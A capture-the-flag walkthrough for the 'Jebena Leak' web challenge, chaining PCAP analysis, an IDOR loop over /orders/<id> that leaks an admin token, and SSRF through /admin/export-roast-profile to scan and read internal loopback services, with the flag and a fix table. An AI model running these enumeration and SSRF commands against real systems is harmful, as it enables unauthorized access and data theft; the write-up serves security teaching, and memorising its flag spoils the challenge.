# Jebena Leak — Walkthrough

- **Category:** Web Security
- **Difficulty:** Hard — 200 points
- **Flag:** `BB{55rf_p1v0t_th3_r045t_l0g_n3v3r_l135}`
- **Tooling:** Burp Suite (MCP / Repeater), Wireshark/`tshark`, `curl`, Python/`base64`

> **Challenge brief**
> *Buna Direct's ordering portal just got popped. Someone leaked customer data and pivoted deeper — the trail goes cold at an internal "roasting webhook." Can you follow it all the way home?*
> *Admins were using `admin/export-roast-profile` to export data.*
> Provided file: `jebena_leak_traffic.pcap.zip`

---

## 0. TL;DR — the kill chain

1. **PCAP** → reassemble three base64 fragments → leak a secret phrase.
2. **Login** with the pre-filled demo creds → low-priv customer session.
3. **IDOR** on `/orders/<id>` → an admin order leaks an `X-Admin-Token`.
4. **SSRF** via `POST /admin/export-roast-profile` → pivot into internal services.
5. Harvest the real fragment from the internal service and **assemble the flag** from the two leaked secrets.

The flag is literally the story: `ssrf_pivot_` + `the_roast_log_never_lies`.

---

## 1. Recon — the provided PCAP

Extract the capture into an **isolated** directory (downloaded files are untrusted):

```bash
mkdir -p jebena_extract
unzip jebena_leak_traffic.pcap.zip -d jebena_extract/
```

### 1.1 What's in it?

```bash
tshark -r jebena_leak_traffic.pcap -q -z io,phs        # protocol hierarchy
tshark -r jebena_leak_traffic.pcap -q -z conv,tcp      # conversations
```

- 16 HTTP packets, all `POST /webhook/roast-log`.
- Traffic: `10.0.4.15 → 10.0.4.201:51000` — the internal **"roasting webhook"** on **port 51000**.

### 1.2 The leaked bodies

```bash
strings -n 4 jebena_leak_traffic.pcap | grep -oE '\{[^{}]*\}'
```

Most batches look normal, but three carry an extra `note_b64` field:

| Batch | `note_b64` |
|-------|------------|
| BATCH-1077 | `dGgzX3IwND` |
| BATCH-1079 | `V0X2wwZ19u` |
| BATCH-1081 | `M3Yzcl9sMTM1` |

### 1.3 Reassemble the secret

Concatenate the fragments **in batch order** and base64-decode:

```bash
echo -n "dGgzX3IwNDV0X2wwZ19uM3Yzcl9sMTM1" | base64 -d
# th3_r045t_l0g_n3v3r_l135
```

> **Secret #1:** `th3_r045t_l0g_n3v3r_l135` → *"the roast log never lies"*

The PCAP's whole purpose: leak this phrase **and** reveal the webhook path `/webhook/roast-log`. (The `10.0.4.x` network is the attacker's capture vantage point — it is **not** reachable from the app later, so treat it as informational.)

---

## 2. Mapping the web app

Target: `https://<instance>.lab.bunabyte.com/`

```bash
curl -s https://<instance>.lab.bunabyte.com/ | head
# Server: Werkzeug/3.1.8 Python/3.11.16   → Flask app
```

Routes discovered by browsing + the brief:
- `/` , `/login` , `/logout`
- `/my-order` → redirects to `/orders/<id>`
- `/admin/export-roast-profile` (the endpoint named in the brief)

### 2.1 Log in (demo creds are pre-filled)

The login page ships with `player` / `buna123` (a **customer** account).

```bash
curl -s -i https://<instance>/login -d 'username=player&password=buna123'
```

Response sets a Flask session cookie and redirects to `/my-order`:

```
Set-Cookie: session=eyJvcmRlcl9pZCI6MTA0Miwicm9sZSI6ImN1c3RvbWVyIiwidXNlcm5hbWUiOiJwbGF5ZXIifQ.<...>
```

Decode the (unsigned-readable) session payload:

```json
{"order_id":1042,"role":"customer","username":"player"}
```

> Note: the cookie is signed. Trying to forge `role:admin` fails without the Flask `SECRET_KEY` (which is **not** the PCAP secret). That path is a dead end — the intended escalation is an IDOR, below.

---

## 3. IDOR — leak the admin token

`/my-order` → `/orders/1042`. The order page renders an **"Account Holder"** and a **"Session Token"** field. For our own order the token is empty — but the object reference `<id>` is trivially enumerable.

Enumerate nearby order IDs (fast, concurrent) and look for a populated token:

```bash
C="session=<your-session-cookie>"
H="<instance>.lab.bunabyte.com"
for id in $(seq 1000 1100); do
  curl -s -b "$C" "https://$H/orders/$id" -o /tmp/o.$id &
  (( id % 20 == 0 )) && wait
done; wait

for id in $(seq 1000 1100); do
  tok=$(grep -A1 'Session Token' /tmp/o.$id | grep 'field-value token' | sed -E 's/<[^>]*>//g' | xargs)
  holder=$(grep -A1 'Account Holder' /tmp/o.$id | grep field-value | sed -E 's/<[^>]*>//g' | xargs)
  [ -n "$tok" ] && [ "$tok" != "—" ] && echo "id=$id holder=$holder token=$tok"
done
```

Result:

```
id=1000  holder=admin_kebede  token=adm_<40-hex>
```

> **Leak:** the admin order (`/orders/1000`, `admin_kebede`) exposes an **`X-Admin-Token`**.
> (Its "Item" field reads *"INTERNAL - Vendor Restock Batch #77"* — a nod to PCAP BATCH-1077.)

---

## 4. SSRF — `admin/export-roast-profile`

Now we have the admin token the brief hinted at. Probe the endpoint:

```
GET  /admin/export-roast-profile   → 405 Method Not Allowed (Allow: OPTIONS, POST)
POST /admin/export-roast-profile   → 403 {"error":"unauthorized - valid X-Admin-Token required"}
```

Add the leaked token:

```
POST /admin/export-roast-profile
X-Admin-Token: adm_<40-hex>
Content-Type: application/json

{}
→ 400 {"error":"profile_url required"}
```

It wants a `profile_url` and **fetches it server-side** — classic SSRF. The response wraps the fetched content:

```json
{"body":"<...fetched page...>","fetched_url":"...","status":200}
```

### 4.1 Confirm SSRF + build a port scanner

Point it at the app's own loopback to confirm, then weaponise the verbose error messages (they distinguish **refused** / **timed out** / **DNS fail** / **200**) into an internal port scanner:

```bash
H="<instance>.lab.bunabyte.com"; T="adm_<40-hex>"
ssrf(){ curl -s "https://$H/admin/export-roast-profile" \
  -H "X-Admin-Token: $T" -H 'Content-Type: application/json' \
  -d "{\"profile_url\":\"$1\"}"; }

ssrf "http://127.0.0.1:5000/"        # → the app itself (200)
```

Scanning `127.0.0.1` reveals the internal services:

| Port | Service |
|------|---------|
| 5000 | the Buna Direct app |
| **8080** | `warehouse-inventory-internal` → routes `/internal/vendor-keys`, `/internal/health` |
| 8081 | `legacy-inventory-v1` (deprecated) |

> **Tip:** the app is single-threaded (`werkzeug` dev server). Scan at **low concurrency (≤6)** — hammering it causes edge `502`s and false negatives.

### 4.2 Harvest the fragment

```bash
ssrf "http://localhost:8080/internal/vendor-keys"
```

```json
{"fragment":"55rf_p1v0t_","internal_note":"rotate_key_before_harvest","vendor":"Sidamo Coffee Exporters"}
```

> **Secret #2 (real fragment):** `55rf_p1v0t_` → *"ssrf_pivot_"*

The decoy on `8081` confirms you're on the right track:

```json
// localhost:8081/internal/vendor-keys
{"fragment":"not_the_real_one","internal_note":"no rotation needed","vendor":"Generic Import Co"}
```

The real note says **`rotate_key_before_harvest`**; the decoy says **`no rotation needed`** — i.e. the *key you rotated out of the PCAP* (`th3_r045t_l0g_n3v3r_l135`) is the other half of the answer.

---

## 5. "Follow it all the way home"

The brief says the trail **goes cold** at the roasting webhook — and it does:

- `10.0.4.201:51000` (from the PCAP) → **times out** (that network is firewalled off).
- `127.0.0.1:51000` → **connection refused** (not present).
- Every non-loopback IP (`172.17.x`, `10.0.4.x`, …) → **times out**.

So the webhook is a deliberate dead end. "Home" = **loopback**, where the SSRF already pivoted us to the `warehouse-inventory-internal` service. The two leaked secrets are the two halves of the flag.

---

## 6. Assemble the flag

| Source | Secret | Decoded |
|--------|--------|---------|
| SSRF → `warehouse-inventory-internal` | `55rf_p1v0t_` | `ssrf_pivot_` |
| PCAP `note_b64` fragments | `th3_r045t_l0g_n3v3r_l135` | `the_roast_log_never_lies` |

```
BB{55rf_p1v0t_th3_r045t_l0g_n3v3r_l135}
```

> ✅ **Flag:** `BB{55rf_p1v0t_th3_r045t_l0g_n3v3r_l135}`

---

## 7. Lessons / vulnerabilities chained

| # | Weakness | Fix |
|---|----------|-----|
| 1 | Sensitive data (webhook secret) sent in cleartext & captured | TLS everywhere; don't embed secrets in webhook payloads |
| 2 | **IDOR** on `/orders/<id>` — no ownership check | Enforce per-object authorization (`order.user == current_user`) |
| 3 | Admin credential rendered into an order page | Never expose tokens in UI/API responses |
| 4 | **SSRF** in `export-roast-profile` — fetches arbitrary URLs | Allow-list hosts/schemes; block loopback & link-local; no raw error reflection |
| 5 | Internal services trust anything that can reach them | Authenticate service-to-service; don't rely on network position |

---

## 8. Recon checklist (reusable)

- [ ] Always open provided PCAPs — `tshark -z io,phs`, `-z conv,tcp`, `strings | grep '{...}'`.
- [ ] Decode/concatenate any `*_b64` / fragment fields (mind the ordering).
- [ ] Check for default/demo creds pre-filled in forms.
- [ ] Test every `/<resource>/<id>` for IDOR; look for leaked tokens/PII in responses.
- [ ] Any server-side "fetch/preview/export URL" feature → test for SSRF; turn verbose errors into an internal port/host scanner.
- [ ] Map internal services via loopback first (low concurrency), then internal IPs/DNS names.
- [ ] Re-read the brief literally — "roasting webhook", "all the way home" were direct hints.
